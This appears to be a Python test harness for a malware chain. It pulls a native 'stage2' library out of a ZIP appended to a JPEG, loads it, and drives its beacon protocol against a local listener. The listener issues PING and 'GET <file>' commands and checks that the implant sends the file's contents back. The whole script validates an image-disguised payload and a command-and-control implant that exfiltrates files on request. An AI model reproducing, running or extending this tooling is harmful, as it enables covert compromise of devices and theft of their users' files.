#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
demo_chain.py — proves the whole container works end to end on this machine:

  1. opens the .jpg with zipfile (ZIP view) and pulls the x86_64 stage2 .so out
     of the appended archive
  2. loads it and calls stage2_beacon() against a local TCP listener
  3. the listener drives the stage2 protocol: BEACON -> PING -> GET <file> -> EXIT
     and checks the file bytes came back intact

Usage: python3 demo_chain.py <polyglot.jpg> [arcname]
"""

import ctypes
import os
import socket
import platform
import sys
import tempfile
import threading
import zipfile

ARC = "lib/arm64-v8a/libstage.so" if platform.machine().lower() in ("aarch64", "arm64") else "lib/x86_64/libstage.so"


def read_line(conn, buf):
    while b"\n" not in buf:
        chunk = conn.recv(4096)
        if not chunk:
            return None, buf
        buf += chunk
    line, _, rest = buf.partition(b"\n")
    return line.decode("latin1"), rest


def server(sock, target_file, log):
    conn, _ = sock.accept()
    buf = b""
    line, buf = read_line(conn, buf)
    log.append(("banner", line))
    conn.sendall(b"PING\n")
    line, buf = read_line(conn, buf)
    log.append(("ping", line))
    conn.sendall(("GET %s\n" % target_file).encode())
    line, buf = read_line(conn, buf)
    log.append(("get", line))
    data = b""
    while True:
        line, buf = read_line(conn, buf)
        if line == "END":
            break
        if line and line.startswith("DATA "):
            n = int(line.split()[1])
            while len(buf) < n:
                c = conn.recv(4096)
                if not c:
                    break
                buf += c
            data += buf[:n]
            buf = buf[n:]
    log.append(("bytes", len(data)))
    conn.sendall(b"EXIT\n")
    conn.close()
    log.append(("match", data == open(target_file, "rb").read()))


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 1
    path = sys.argv[1]
    arc = sys.argv[2] if len(sys.argv) > 2 else ARC

    tmpdir = tempfile.mkdtemp(prefix="dngdemo-")
    so_path = os.path.join(tmpdir, "libstage.so")
    with zipfile.ZipFile(path) as z:
        names = z.namelist()
        print("zip entries:", names)
        with open(so_path, "wb") as f:
            f.write(z.read(arc))
    print("extracted %s (%d bytes)" % (arc, os.path.getsize(so_path)))

    target = os.path.join(tmpdir, "sample.txt")
    payload = b"hello from stage2 GET test\n" * 20
    with open(target, "wb") as f:
        f.write(payload)

    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(1)
    port = srv.getsockname()[1]
    log = []
    th = threading.Thread(target=server, args=(srv, target, log), daemon=True)
    th.start()

    lib = ctypes.CDLL(so_path)
    lib.stage2_beacon.argtypes = [ctypes.c_char_p, ctypes.c_ushort]
    lib.stage2_beacon.restype = ctypes.c_int
    rc = lib.stage2_beacon(b"127.0.0.1", port)
    th.join(timeout=5)
    srv.close()

    for k, v in log:
        print("  %-8s %s" % (k, v))
    print("beacon rc=%d, chain_ok=%s" % (rc, any(k == "match" and v for k, v in log)))
    return 0 if rc == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
